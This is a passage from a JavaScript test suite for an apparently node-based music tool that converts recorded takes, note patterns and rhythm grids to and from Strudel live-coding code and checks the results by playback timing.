  const t0 = Date.now();
  const r = takeToCode(take, { grid: 24, sound: 'sawtooth' });
  const guardMsg = guardCode(r.code);
  const T = r.ticksPerBar;
  const want = r.debugSteps.flatMap((s) => s.notes.map((n) => ({ a: s.s / T, b: (s.s + s.dur) / T, name: noteName(n), v: Math.round(s.vel * 100) / 100 }))).sort((x, y) => x.a - y.a || x.name.localeCompare(y.name));
  const got = (await evaluate(r.code, false)).queryArc(0, r.bars).filter((h) => h.hasOnset()).map((h) => ({ a: h.whole.begin.valueOf(), b: h.whole.end.valueOf(), name: String(h.value.note), v: h.value.velocity })).sort((x, y) => x.a - y.a || x.name.localeCompare(y.name));
  const ms = Date.now() - t0;
  const same = got.length === want.length && want.every((w, i) => Math.abs(w.a - got[i].a) < 1e-9 && Math.abs(w.b - got[i].b) < 1e-9 && w.name === got[i].name && Math.abs(w.v - got[i].v) < 1e-9);
  console.log(`   take: ${events.length} notes, ${r.bars} bars, ${r.lanes} lanes, ${r.sections} sections, ${r.codeChars} characters, generated and played in ${ms} ms`);
  check('Take code: a two-minute take (60 bars) plays in real Strudel with every note at the right time, pitch, length and velocity', same && r.bars >= 60 && r.bars <= 61 && want.length >= events.length - 5);
  const widest = Math.max(...r.code.split('\n').map((l) => l.length));
  check('Take code: the generated code passes the same code check as everything else, and a two-minute take fits in one section whose strings stay under the 8000-character limit of a Note Pattern', guardMsg === null && r.sections === 1 && widest < 8000 && /\.slow\(\d+\)/.test(r.code) && /\.velocity\("/.test(r.code));
  const rs = takeToCode(take, { grid: 24, sound: 'sawtooth', maxChars: 1200 });
  const gotS = (await evaluate(rs.code, false)).queryArc(0, rs.bars).filter((h) => h.hasOnset()).map((h) => ({ a: h.whole.begin.valueOf(), b: h.whole.end.valueOf(), name: String(h.value.note), v: h.value.velocity })).sort((x, y) => x.a - y.a || x.name.localeCompare(y.name));
  const wantS = rs.debugSteps.flatMap((s) => s.notes.map((n) => ({ a: s.s / rs.ticksPerBar, b: (s.s + s.dur) / rs.ticksPerBar, name: noteName(n), v: Math.round(s.vel * 100) / 100 }))).sort((x, y) => x.a - y.a || x.name.localeCompare(y.name));
  check('Take code: with a small limit the same take is cut into arrange sections, one slowed sequence per lane, and still plays every note', rs.sections > 3 && /^\$: arrange\(/m.test(rs.code) && gotS.length === wantS.length && wantS.every((w, i) => Math.abs(w.a - gotS[i].a) < 1e-9 && Math.abs(w.b - gotS[i].b) < 1e-9 && w.name === gotS[i].name && Math.abs(w.v - gotS[i].v) < 1e-9) && Math.max(...rs.code.split('\n').map((l) => l.length)) < 2600);
  // the generated code reads back into modules and plays the same notes
  const events2 = async (code, n) => (await evaluate(code, false)).queryArc(0, n).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.valueOf().toFixed(6)} ${h.whole.end.valueOf().toFixed(6)} ${h.value.note} ${h.value.velocity === undefined ? '' : (+h.value.velocity).toFixed(2)}`).sort();
  const { importStrudel: impT } = await import('../src/importer.js');
  const roundTrip = async (code, bars) => { const imp = impT(code); if (imp.error) return { err: imp.error }; const back = compile(imp.graph).code; return { skipped: imp.report.skipped, types: imp.graph.nodes.map((n) => n.type), same: JSON.stringify(await events2(back, bars)) === JSON.stringify(await events2(code, bars)) }; };
  const rt1 = await roundTrip(r.code, r.bars);
  check('Take code: the two-minute take imports with nothing skipped (as Note Pattern modules) and plays the same notes, times and velocities' + (rt1.skipped?.length ? ' [' + rt1.skipped.map((x) => x.reason).join('; ').slice(0, 200) + ']' : ''), !rt1.err && rt1.skipped.length === 0 && rt1.same && rt1.types.filter((x) => x === 'notetext').length >= 2);
  const rs2 = takeToCode(take, { grid: 24, sound: 'sawtooth', maxChars: 450 });
  const rt2 = await roundTrip(rs2.code, rs2.bars);
  check('Take code: a take cut into many sections (more than six: ' + rs2.sections + ') imports into nested Arrange modules with nothing skipped, and plays the same notes' + (rt2.skipped?.length ? ' [' + rt2.skipped.map((x) => x.reason).join('; ').slice(0, 200) + ']' : ''), !rt2.err && rt2.skipped.length === 0 && rt2.same && rt2.types.filter((x) => x === 'arrange').length >= 2);
  // loop over part of it
  const loopR = takeToCode(take, { grid: 24, loop: { start: 2, bars: 3 }, sound: 'sawtooth' });
  const flat = (code, a, b, shift = 0) => (async () => (await evaluate(code, false)).queryArc(a, b).filter((h) => h.hasOnset()).map((h) => `${(h.whole.begin.valueOf() - shift).toFixed(6)} ${h.value.note}`).sort())();
  const full24 = await flat(r.code, 2, 5), looped = await flat(loopR.code, 0, 3), looped2 = await flat(loopR.code, 3, 6, 3);
  check('Take code: .ribbon(2, 3) plays bars 3 to 5 of the take and then plays them again', JSON.stringify(looped.map((x) => x)) === JSON.stringify(full24.map((x) => { const [a, n] = x.split(' '); return `${(+a - 2).toFixed(6)} ${n}`; }).sort()) && JSON.stringify(looped2) === JSON.stringify(looped));
  // small cases
  const one = (events2, o = {}) => takeToCode({ bpm: 120, beatsPerBar: 4, events: events2 }, { grid: 24, sound: 'sine', ...o });
  const tie = one([{ t: 3.5, d: 2, n: 60, v: 0.8 }, { t: 8, d: 1, n: 62, v: 0.8 }]);
  const tieEv = (await evaluate(tie.code, false)).queryArc(0, 3).filter((h) => h.hasOnset());
  check('Take code: a note that crosses a bar line stays one note', tieEv.length === 2 && Math.abs(tieEv[0].whole.begin.valueOf() - 3.5 / 4) < 1e-9 && Math.abs(tieEv[0].whole.end.valueOf() - 5.5 / 4) < 1e-9);
  const chord = one([{ t: 0, d: 1, n: 60, v: 0.8 }, { t: 0, d: 1, n: 64, v: 0.8 }, { t: 0, d: 1, n: 67, v: 0.8 }]);
  check('Take code: notes that start together and last the same time are written as one chord', /\[c4,e4,g4\]/.test(chord.code) && chord.lanes === 1 && chord.steps === 1);
  const small = one([{ t: 0, d: 1.1, n: 60 }, { t: 1, d: 1, n: 62 }]), big = one([{ t: 0, d: 3, n: 60 }, { t: 1, d: 1, n: 62 }]);
  check('Take code: a small overlap stays in one lane (the earlier note ends where the next begins), a big one gets its own lane', small.lanes === 1 && small.shortened === 1 && big.lanes === 2);
  const grid4 = one([{ t: 0.07, d: 0.2, n: 60 }, { t: 0.55, d: 0.2, n: 62 }], { grid: 4 });
  const g4ev = (await evaluate(grid4.code, false)).queryArc(0, 1).filter((h) => h.hasOnset()).map((h) => h.whole.begin.valueOf());
  check('Take code: a 16th-note grid snaps notes to sixteenths of a bar', g4ev.length === 2 && g4ev.every((x) => Math.abs(x * 16 - Math.round(x * 16)) < 1e-9));
  const cut = takeToCode({ bpm: 120, beatsPerBar: 4, events: Array.from({ length: 40 }, (_, i) => ({ t: i * 2, d: i === 11 ? 40 : 1.5, n: 60 + (i % 7), v: 0.7 })) }, { grid: 24, maxChars: 60, sound: 'sine' });
  const cutEv = (await evaluate(cut.code, false)).queryArc(0, cut.bars).filter((h) => h.hasOnset());
  check('Take code: a take cut into several sections still plays every note, and a note running past the end of a section is cut there and counted', cut.sections > 3 && cutEv.length === 40 && cut.truncated >= 1);
  const bad = takeToPattern({ bpm: 120, events: [{ t: 0, d: 1, n: 60 }, { t: -1, d: 1, n: 60 }, { t: 0, d: 1, n: 200 }, { t: 'x', d: 1, n: 60 }] });
  check('Take code: events that are not valid notes are left out and counted, not written', bad.notes === 1 && bad.dropped === 3);
  check('Take code: note names match Strudel (60 is c4, 61 is c#4, 48 is c3)', noteName(60) === 'c4' && noteName(61) === 'c#4' && noteName(48) === 'c3' && noteName(21) === 'a0');
}
// Hit Pattern: a rhythm written as text, into a Sample or an Instrument.
{
  const { importStrudel: impH } = await import('../src/importer.js');
  const { emptyGraph: eg3, makeNode: mn3 } = await import('../src/graph.js');
  const evs = async (code, n = 2) => (await evaluate(code, false)).queryArc(0, n).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.valueOf().toFixed(6)} ${h.whole.end.valueOf().toFixed(6)} ${h.value.s ?? ''} ${h.value.note ?? ''}`).sort();
  const build = (rhythmType, rhythmText, sink) => { const g3 = eg3(), N3 = (ty, p = {}) => { const nn = mn3(ty, 0, 0, p); g3.nodes.push(nn); return nn; }; const w3 = (a, b, port) => g3.wires.push({ id: 'w' + g3.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } }); const h = N3('hitpattern', { text: rhythmText }), o = N3('output'); if (sink === 'sample') { const s3 = N3('sample', { name: 'bd' }); w3(h, s3, 'in'); w3(s3, o, 'in'); } else { const m3 = N3('melody', { steps: 4, scale: 'off', cells: [{ n: ['c3'], len: 1, vel: 1 }, { n: ['e3'], len: 1, vel: 1 }, { n: ['g3'], len: 1, vel: 1 }, { n: ['c4'], len: 1, vel: 1 }] }), sy = N3('synth', { wave: 'sawtooth' }); w3(m3, sy, 'in'); w3(h, sy, 'rhythm'); w3(sy, o, 'in'); } return compile(g3); };
  const smp = build('hit', 'x ~ x*2 [x x]', 'sample');
  check('Hit Pattern: into a Sample it writes .struct("…") with the text as it is, and the engine plays exactly that rhythm', /\.struct\(\/\* Hit Pattern \*\/ "x ~ x\*2 \[x x\]"\)/.test(smp.code) && smp.issues.length === 0 && JSON.stringify(await evs(smp.code, 1)) === JSON.stringify(await evs('setcpm(120/4)\n$: s("bd").struct("x ~ x*2 [x x]")', 1)));
  const inst = build('hit', 'x ~ x*2 [x x]', 'synth');
  const instEv = (await evaluate(inst.code, false)).queryArc(0, 1).filter((h) => h.hasOnset());
  check('Hit Pattern: into an Instrument it puts that rhythm on the melody: .struct("…") sits between the notes and .s(…), and the notes are picked at each hit', /\.struct\(\/\* Hit Pattern \*\/ "x ~ x\*2 \[x x\]"\)\s*\.s\("sawtooth"\)/.test(inst.code) && inst.issues.length === 0 && instEv.length === 5 && instEv.every((h) => /^[a-g]#?\d$/.test(String(h.value.note))));
  const oldBack = impH('setcpm(120/4)\n\n$: s("bd").struct("x ~ x x")');
  check('Hit Pattern: a rhythm that fits the Rhythm Sequencer still becomes one (nothing changes for short patterns)', oldBack.report.skipped.length === 0 && oldBack.graph.nodes.some((n) => n.type === 'rhythm') && !oldBack.graph.nodes.some((n) => n.type === 'hitpattern'));
  const longR = 'x ~ x*2 [x x] ~@3 x x ~ [x x x] x ~ x x ~@2 x [x x] ~ x x ~ x ~ x x x ~ x';
  const longSmp = impH(`setcpm(120/4)\n\n$: s("hh").struct("${longR}")`);
  const hpn = longSmp.graph?.nodes.find((n) => n.type === 'hitpattern');
  check('Hit Pattern: a long rhythm on a Sample imports as a Hit Pattern with its text kept exactly, nothing skipped, and plays the same hits', !longSmp.error && longSmp.report.skipped.length === 0 && hpn && hpn.params.text === longR && JSON.stringify(await evs(compile(longSmp.graph).code, 2)) === JSON.stringify(await evs(`setcpm(120/4)\n$: s("hh").struct("${longR}")`, 2)));
  const notesImp = impH('setcpm(120/4)\n\n$: note("c3 e3 g3 c4").struct("x ~ x x").s("sawtooth")');
  check('Hit Pattern: a short rhythm on a melody imports as a Rhythm Sequencer wired into the Instrument, and plays the same notes', notesImp.report.skipped.length === 0 && notesImp.graph.nodes.some((n) => n.type === 'rhythm') && JSON.stringify(await evs(compile(notesImp.graph).code, 2)) === JSON.stringify(await evs('setcpm(120/4)\n$: note("c3 e3 g3 c4").struct("x ~ x x").s("sawtooth")', 2)));
  const notesLong = impH(`setcpm(120/4)\n\n$: note("c3 e3 g3 c4").struct("${longR}").s("sawtooth")`);
  check('Hit Pattern: a long rhythm on a melody imports as a Hit Pattern into the Instrument, and plays the same notes', notesLong.report.skipped.length === 0 && notesLong.graph.nodes.some((n) => n.type === 'hitpattern') && JSON.stringify(await evs(compile(notesLong.graph).code, 2)) === JSON.stringify(await evs(`setcpm(120/4)\n$: note("c3 e3 g3 c4").struct("${longR}").s("sawtooth")`, 2)));
  const euclidNotes = impH('setcpm(120/4)\n\n$: note("c3 e3 g3 c4").struct("x(3,8)").s("sawtooth")');
  check('Hit Pattern: a euclidean rhythm on a melody is kept as written too', euclidNotes.report.skipped.length === 0 && euclidNotes.graph.nodes.some((n) => n.type === 'hitpattern' && n.params.text === 'x(3,8)'));
}
// The piano roll and hit strip: the numbers behind them.
{
  const { periodOf, rollLayout, hitLayout, pxPerCycle } = await import('../src/rollview.js');
  const { queryPatch } = await import('../src/snapshot.js');
  check('Piano roll: a plain pattern is one cycle, a <a b c> group runs three, two groups of 2 and 3 run six, and nested groups count too', periodOf('c3 e3 g3') === 1 && periodOf('<c3 e3 g3>') === 3 && periodOf('<a b> <c d e>') === 6 && periodOf('[<a b> c]@2 d') === 2 && periodOf('<[a b] c [d e f]>') === 3 && periodOf('') === 1);
  check('Piano roll: a long cycle count is capped at 64, and groups inside brackets and weights are read correctly', periodOf('<a b c d e f g h i j> <a b c d e f g h i j k>') === 64 && periodOf('<a@3 b> c') === 2 && periodOf('<[a,b]@2 c>') === 2);
  const ev = [{ start: 0, end: 0.5, note: 'c4', velocity: 1 }, { start: 0.5, end: 1, note: 'g4', velocity: 0.5 }, { start: 1, end: 2.5, note: 'c4' }];
  const lay = rollLayout(ev, { cycles: 2, ppc: 100 });
  check('Piano roll: notes sit at their time and pitch, longer notes are wider, a higher note is higher up, and loudness is kept', lay.notes.length === 3 && Math.abs(lay.notes[0].x) < 1e-9 && Math.abs(lay.notes[1].x - 50) < 1e-9 && lay.notes[1].y < lay.notes[0].y && lay.notes[2].w > lay.notes[0].w && lay.notes[1].v === 0.5 && lay.notes[2].v === 0.8);
  check('Piano roll: it is always at least an octave tall (a few notes do not look huge), and a note running past the end is cut at the end', lay.hi - lay.lo >= 11 && Math.abs(lay.notes[2].x + lay.notes[2].w - 200) < 2);
  const { timeScaleOf } = await import('../src/rollview.js');
  const tg = { nodes: [{ id: 'a', type: 'notetext', params: {} }, { id: 'b', type: 'synth', params: {} }, { id: 'c', type: 'stack', params: {} }, { id: 'd', type: 'slow', params: { n: 61 } }, { id: 'e', type: 'fast', params: { n: 2 } }, { id: 'o', type: 'output', params: {} }], wires: [{ from: { node: 'a' }, to: { node: 'b' } }, { from: { node: 'b' }, to: { node: 'c' } }, { from: { node: 'c' }, to: { node: 'd' } }, { from: { node: 'd' }, to: { node: 'e' } }, { from: { node: 'e' }, to: { node: 'o' } }] };
  check('Piano roll: a Slow or Fast module further along the wire changes how many bars the pattern spans (61 slow and 2 fast is 30.5), and nothing there means 1', Math.abs(timeScaleOf(tg, 'a') - 30.5) < 1e-9 && timeScaleOf({ nodes: [{ id: 'a', type: 'notetext', params: {} }], wires: [] }, 'a') === 1);
  const hl = hitLayout([{ start: 0, end: 0.25 }, { start: 0.5, end: 0.75 }], { cycles: 1, ppc: 200 });
  check('Hit strip: hits are placed by their time across the cycle', hl.hits.length === 2 && Math.abs(hl.hits[1].x - 100) < 1e-9 && hl.width === 200);
  check('Piano roll: a long pattern is shown at a readable size and scrolls, or is fitted into the box', pxPerCycle(60, 260, false) === 44 && Math.abs(pxPerCycle(60, 260, true) * 60 - 260) < 1e-6 && pxPerCycle(1, 260, false) === 150);
  const qe = await queryPatch('$: note("c3@3 e3")', 1), qh = await queryPatch('$: note("c3").struct("x ~ x*2")', 1);
  check('Piano roll and hit strip: the real engine gives back the notes and hits the picture draws (and a held note is longer)', qe.length === 2 && (qe[0].end - qe[0].start) > (qe[1].end - qe[1].start) && qh.length === 3);

  const E = await import('../src/rolledit.js');
  const pe = E.parseEditable('c4@3 ~ e4 ~@2', '0.8@3 ~ 0.5 ~@2', 'notes');
  check('Click editing: a flat note sequence with matching loudness is read, and written back exactly', pe && pe.total === 7 && E.writeEditable(pe.steps, true).text === 'c4@3 ~ e4 ~@2' && E.writeEditable(pe.steps, true).vel === '0.8@3 ~ 0.5 ~@2');
  check('Click editing: brackets, groups, repeats, loudness with other steps, and odd words are not editable from the picture', ['[c3 e3] g3', '[c3]', '<c3 e3>', 'c3*2', 'c3!2 e3', 'hello'].every((t) => !E.parseEditable(t, '', 'notes')) && !E.parseEditable('c4 e4', '0.8', 'notes') && !E.parseEditable('x*2', '', 'hits'));
  const r1 = E.addAt(pe.steps, 5, 'g4', '0.8');
  check('Click editing: clicking inside a rest splits it around a new note and the total length does not change', r1 && E.writeEditable(r1.steps, true).text === 'c4@3 ~ e4 g4 ~' && r1.index === 3 && r1.steps.reduce((t, x) => t + x.w, 0) === 7 && E.addAt(pe.steps, 0, 'g4') === null);
  check('Click editing: removing a note leaves a rest, and rests that meet are joined', E.writeEditable(E.removeAt(pe.steps, 2).steps, true).text === 'c4@3 ~@4' && E.writeEditable(E.removeAt(pe.steps, 2).steps, true).vel === '0.8@3 ~@4');
  check('Click editing: dragging a note longer takes from the rest after it, shorter gives one back, and it never runs into the next note', E.writeEditable(E.resizeAt(pe.steps, 2, 3).steps, true).text === 'c4@3 ~ e4@3' && E.writeEditable(E.resizeAt(pe.steps, 0, 2).steps, true).text === 'c4@2 ~@2 e4 ~@2' && E.resizeAt(pe.steps, 0, 5) === null && E.resizeAt(pe.steps, 2, 4) === null);
  check('Click editing: a pitch change keeps the steps, and a hit strip toggles hits and rests', E.writeEditable(E.setWord(pe.steps, 2, 'f4').steps, true).text === 'c4@3 ~ f4 ~@2' && (() => { const h = E.parseEditable('x ~ x x', '', 'hits'); const a = E.addAt(h.steps, 1, 'x', ''); return E.writeEditable(a.steps, false).text === 'x x x x' && E.writeEditable(E.removeAt(h.steps, 0).steps, false).text === '~@2 x x'; })());

  const HT = await import('../src/hittree.js');
  const t1 = HT.parseHitTree('x ~ [x x] x@2');
  check('Hit tree: steps, groups and weights are read and written back unchanged', t1 && t1.length === 4 && t1[2].kids.length === 2 && t1[3].w === 2 && HT.writeHitTree(t1) === 'x ~ [x x] x@2');
  check('Hit tree: repeats are opened out so they can be edited (x*2, [x ~]*2, x!2)', HT.writeHitTree(HT.parseHitTree('x*2 ~')) === '[x x] ~' && HT.writeHitTree(HT.parseHitTree('[x ~]*2')) === '[[x ~] [x ~]]' && HT.writeHitTree(HT.parseHitTree('x!2 ~')) === 'x x ~' && HT.writeHitTree(HT.parseHitTree('x*2@3')) === '[x x]@3');
  check('Hit tree: alternation, stacks, chance, euclid and other words are not read', ['<x x>', '[x,x]', 'x?', 'x(3,8)', 'hh x', '[x x', 'x x]', ''].every((t) => HT.parseHitTree(t) === null));
  const L1 = HT.layoutHitTree(t1), near = (a, b) => Math.abs(a - b) < 1e-9;
  check('Hit tree: a group squeezes into one step, and a weighted step is wider', L1.leaves.length === 5 && near(L1.leaves[2].a, 0.25 * 1) === false && near(L1.leaves[2].a, 2 / 5) && near(L1.leaves[3].b - L1.leaves[3].a, (1 / 5) / 2) && L1.groups.length === 1);
  const toggled = HT.toggleAt(t1, [0]), wide = HT.parseHitTree('x ~@4 x');
  check('Hit tree: clicking flips a hit and a rest, and a wide rest is split around the new hit', HT.writeHitTree(toggled) === '~ ~ [x x] x@2' && HT.writeHitTree(HT.toggleAt(wide, [1], 2)) === 'x ~@2 x ~ x' && HT.writeHitTree(HT.toggleAt(t1, [2, 1])) === 'x ~ [x ~] x@2');
  check('Hit tree: shift-click cuts a step in two and alt-click folds a group back', HT.writeHitTree(HT.splitAt(t1, [0])) === '[x x] ~ [x x] x@2' && HT.writeHitTree(HT.splitAt(t1, [1])) === 'x [~ ~] [x x] x@2' && HT.writeHitTree(HT.mergeAt(t1, [2, 0])) === 'x ~ x x@2' && HT.mergeAt(t1, [0]) === null);
  const eng = await queryPatch('$: note("c3").struct("' + HT.writeHitTree(HT.parseHitTree('x*2 ~ [x ~ x]@2 x')) + '")', 1), expectLeaves = HT.layoutHitTree(HT.parseHitTree('x*2 ~ [x ~ x]@2 x')).leaves.filter((l) => !l.rest);
  check('Hit tree: the real engine plays the hits where the picture puts them', eng.length === expectLeaves.length && eng.every((e, i) => Math.abs(e.start - expectLeaves[i].a) < 1e-6));

  const [qa, qb, qc] = await Promise.all([queryPatch('$: note("c3 f3 g#3 ~ e4 f4")', 1), queryPatch('$: note("c3 f3 g#3 c4")', 1), queryPatch('$: note("a3 ~ ~ b3")', 1)]);
  check('Piano roll: pictures asking at the same moment each get their own notes (5, 4 and 2 here)', qa.length === 5 && qb.length === 4 && qc.length === 2);

  const ch = E.parseEditable('c3 f3 [g#3,f3] ~ c4', '', 'notes');
  check('Click editing: chords like [g#3,f3] are read, a pitch can be added, removed or moved inside one, and a chord of one note is written as a single note', ch && ch.steps[2].n === '[g#3,f3]' && E.writeEditable(E.addPitch(ch.steps, 0, 'e3').steps, false).text === '[c3,e3] f3 [g#3,f3] ~ c4' && E.writeEditable(E.removePitch(ch.steps, 2, 'g#3').steps, false).text === 'c3 f3 f3 ~ c4' && E.writeEditable(E.movePitch(ch.steps, 2, 'f3', 'c4').steps, false).text === 'c3 f3 [g#3,c4] ~ c4' && E.addPitch(ch.steps, 0, 'c3') === null && E.writeEditable(E.removePitch(ch.steps, 4, 'c4').steps, false).text === 'c3 f3 [g#3,f3] ~@2');

  {
    const { importStrudel: imp } = await import('../src/importer.js'), { compile: comp } = await import('../src/compile.js');
    const { emptyGraph: eg9, makeNode: mn9 } = await import('../src/graph.js');
    const mk = (kind, text) => { const g = eg9(), N = (ty, p = {}) => { const n = mn9(ty, 0, 0, p); g.nodes.push(n); return n; }, W = (a, b, port) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } }); const o = N('output');
      if (kind === 'notes') { const nt = N('notetext', { text, vel: '' }), sy = N('synth', { wave: 'sine' }); W(nt, sy, 'in'); W(sy, o, 'in'); } else { const hp = N('hitpattern', { text }), sm = N('sample', { name: 'bd' }); W(hp, sm, 'in'); W(sm, o, 'in'); } return comp(g).code; };
    const types = (code) => imp(code).graph.nodes.map((n) => n.type).join(',');
    check('Round trip: a short Note Pattern comes back as a Note Pattern (its code carries a comment saying so), and the same notes without the comment still become a Melody Sequencer', types(mk('notes', 'c3 f3 [g#3,f3] ~ c4')).includes('notetext') && types(mk('notes', 'c3 f3 [g#3,f3] ~ c4').replace('/* Note Pattern */ ', '')).includes('melody') && !types(mk('notes', 'c3 f3 [g#3,f3] ~ c4').replace('/* Note Pattern */ ', '')).includes('notetext'));
    check('Round trip: a short Hit Pattern comes back as a Hit Pattern with its text unchanged, and without the comment it becomes a Rhythm Sequencer', (() => { const g = imp(mk('hits', 'x ~ x x')).graph; return g.nodes.some((n) => n.type === 'hitpattern' && n.params.text === 'x ~ x x'); })() && imp(mk('hits', 'x ~ x x').replace('/* Hit Pattern */ ', '')).graph.nodes.some((n) => n.type === 'rhythm'));
    const rt = imp(mk('notes', 'c3@3 ~ e3 [g3,b3]@2')).graph.nodes.find((n) => n.type === 'notetext');
    check('Round trip: the Note Pattern text is kept exactly, and a sequence of two (code, import, code) is stable', rt && rt.params.text === 'c3@3 ~ e3 [g3,b3]@2' && comp(imp(mk('notes', 'c3@3 ~ e3 [g3,b3]@2')).graph).code === mk('notes', 'c3@3 ~ e3 [g3,b3]@2'));
  }
}

// ---------- converting between grid and text modules ----------
{
  const { melodyToNotes, hitsToText, notesToMelody, hitsToRhythm } = await import('../src/convert.js');
  const { emptyGraph, makeNode: mkn } = await import('../src/graph.js'), { defaultParams: dp, makeCells: mc } = await import('../src/modules.js');
  const build = (kind, params, withKey) => {
    const g = emptyGraph(), N = (ty, p = {}) => { const n = mkn(ty, 0, 0, p); g.nodes.push(n); return n; }, W = (a, b, port) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
    const o = N('output'), src = N(kind, params), snd = kind === 'melody' || kind === 'notetext' ? N('synth', { wave: 'sine' }) : N('sample', { name: 'bd' });
    W(src, snd, 'in'); W(snd, o, 'in'); if (withKey) { const k = N('key', { root: 'D', scale: 'minor' }); W(k, src, 'key'); }
    return { g, src };
  };
  const events = async (g) => (await evaluate(compile(g).code, false)).queryArc(0, 4).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()}-${h.whole.end.toFraction()} ${[].concat(h.value.note ?? h.value.s).join(',').toLowerCase()} ${h.value.velocity ?? ''}`).sort().join(' | ');
  const asType = (g, id, r) => { const g2 = JSON.parse(JSON.stringify(g)), n = g2.nodes.find((x) => x.id === id); n.type = r.type; n.params = r.params; g2.wires = g2.wires.filter((w) => w.to.node !== id); return g2; };
  const melCells = (spec) => { const cells = mc('melody', spec.length); spec.forEach((x, i) => { if (x) cells[i] = { ...cells[i], ...x }; }); return cells; };
  const same = async (kind, params, withKey, conv, label) => {
    const { g, src } = build(kind, params, withKey), r = conv(g, src);
    const ea = await events(g), eb = r.error ? '' : await events(asType(g, src.id, r));
    check(`Convert: ${label} (${r.error || 'converted'})`, !r.error && ea === eb);
    if (!r.error && ea !== eb) console.log('   before:', ea, '\n   after: ', eb, '\n   text:', r.params.text);
    return r;
  };
  await same('melody', { ...dp('melody'), steps: 8, scale: 'off', mode: 'steps', cells: melCells([{ n: 'c3', len: 2, vel: 0.5 }, null, { n: ['e3', 'g3'] }, null, { n: 'a3', vel: 0.7 }, null, { n: 'c4' }, null]) }, false, melodyToNotes, 'a Melody Sequencer with names, a chord, a held note and loudness plays the same as its Note Pattern');
  await same('melody', { ...dp('melody'), steps: 4, scale: 'off', mode: 'steps', cells: melCells([{ d: 0 }, { d: 2 }, { d: 4 }, { d: -3 }]) }, true, melodyToNotes, 'scale degrees from a Key become the same notes as names');
  await same('melody', { ...dp('melody'), steps: 16, scale: 'off', mode: 'pace', cells: melCells(Array.from({ length: 16 }, (_, i) => (i % 3 ? null : { n: ['c3', 'e3', 'g3'][(i / 3) % 3] }))) }, false, melodyToNotes, 'a 16-step melody on a steady pace keeps its slow timing');
  await same('rhythm', { ...dp('rhythm'), steps: 8, mode: 'steps', cells: Array.from({ length: 8 }, (_, i) => ({ on: [0, 3, 4, 6].includes(i), len: i === 6 ? 2 : 1 })) }, false, (g, n) => hitsToText(n), 'a Rhythm Sequencer plays the same as its Hit Pattern');
  await same('notetext', { text: 'c3@3 ~ e3 [g3,b3]@2 ~', vel: '0.9@3 ~ 0.6 0.7@2 ~' }, false, (g, n) => notesToMelody(n), 'a Note Pattern with a chord, held notes and loudness plays the same as its Melody Sequencer');
  await same('hitpattern', { text: 'x ~ x@2 ~@2 x' }, false, (g, n) => hitsToRhythm(n), 'a Hit Pattern plays the same as its Rhythm Sequencer');
  check('Convert: a melody turned into text and back gives the same grid', (() => { const { g, src } = build('melody', { ...dp('melody'), steps: 4, scale: 'off', mode: 'steps', cells: melCells([{ n: 'c3' }, null, { n: ['e3', 'g3'], len: 2 }, null]) }, false), t = melodyToNotes(g, src), back = notesToMelody({ params: t.params }); return !back.error && back.params.steps === 4 && back.params.cells[0].n === 'c3' && back.params.cells[2].len === 2 && back.params.cells[2].n.join() === 'e3,g3'; })());
  check('Convert: text that a grid cannot hold stays text, with a reason', ['c3 [e3 g3]', '<c3 e3>', 'c3*2', 'c3@20'].every((t) => notesToMelody({ params: { text: t, vel: '' } }).error) && ['x [x x]', '<x ~>', 'x*3', 'x@20'].every((t) => hitsToRhythm({ params: { text: t } }).error));
  check('Convert: an empty grid refuses', (() => { const { g, src } = build('melody', { ...dp('melody'), steps: 4, scale: 'off', mode: 'steps', cells: melCells([null, null, null, null]) }, false); return !!melodyToNotes(g, src).error; })());
}

// ---------- importing a song that repeats the same sound on every line ----------
{
  const { importStrudel: imp } = await import('../src/importer.js');
  const song = `setcpm(125 / 4)
$: arrange(
  [5, note("~").s("sawtooth")],
  [4, cat(note("c3 e2 c3 c3 e2 c3 d2 e2").s("sawtooth"), note("g2 b1 g2 g2 b1 g2 a1 b1").s("sawtooth"), note("d3 f#2 d3 d3 f#2 d3 d2 f#2").s("sawtooth"))],
  [3, cat(note("c3 e2").s("sawtooth"), note("g2 b1").s("sawtooth"))],
  [1, note("~")]
).clip(0.85).attack(0.008).release(0.075).lpf(1200).hpf(85).gain(0.16).late(0.375)
$: arrange([1, note("~").s("sawtooth")], [4, cat(note("g3").s("sawtooth"), note("d3").s("sawtooth"), note("f#3").s("sawtooth"))], [1, note("~")]).clip(0.94).attack(0.045).lpf(950).gain(0.085)
`;
  const r = imp(song), out = compile(r.graph).code, evs = async (c) => (await evaluate(c, false)).queryArc(0, 14).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()}-${h.whole.end.toFraction()} ${JSON.stringify(Object.entries(h.value).sort())}`).sort().join('|');
  check('Import: lines that repeat the same sound share ONE synth per layer (here 2, not one per note line)', r.graph.nodes.filter((n) => n.type === 'synth').length === 2);
  check('Import: a cat of plain note lines becomes one Note Pattern that alternates by cycle, and the module count stays small', r.graph.nodes.length <= 20 && r.graph.nodes.some((n) => n.type === 'notetext' && /^<\[c3 e2/.test(n.params.text)));
  check('Import: the song plays exactly the same events as the original code', (await evs(song)) === (await evs(out)));
  const again = imp(compile(r.graph).code);
  check('Import: rebuilding a board from its own code (the Rebuild button) keeps the module count and plays the same', !again.error && again.graph.nodes.length <= r.graph.nodes.length && (await evs(compile(again.graph).code)) === (await evs(out)));
  const mix = imp(`$: cat(note("c3 e3").s("sawtooth"), note("g3 b3").s("square"))`).graph;
  check('Import: lines with different sounds keep their own synths', mix.nodes.filter((n) => n.type === 'synth').length === 2);
  const alt = imp(`$: cat(note("<c3 e3> g3").s("sawtooth"), note("g3 b3").s("sawtooth"))`).graph;
  check('Import: a line that alternates by itself is not folded into the pattern text (the cat stays)', alt.nodes.some((n) => n.type === 'cat') && alt.nodes.filter((n) => n.type === 'synth').length === 1);
}

// ---------- importing: an effect every lane ends with is written once ----------
{
  const { importStrudel: imp } = await import('../src/importer.js');
  const evs = async (c) => (await evaluate(c, false)).queryArc(0, 8).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()}-${h.whole.end.toFraction()} ${JSON.stringify(Object.entries(h.value).sort())}`).sort().join('|');
  const count = (g, t) => g.nodes.filter((n) => n.type === t).length;
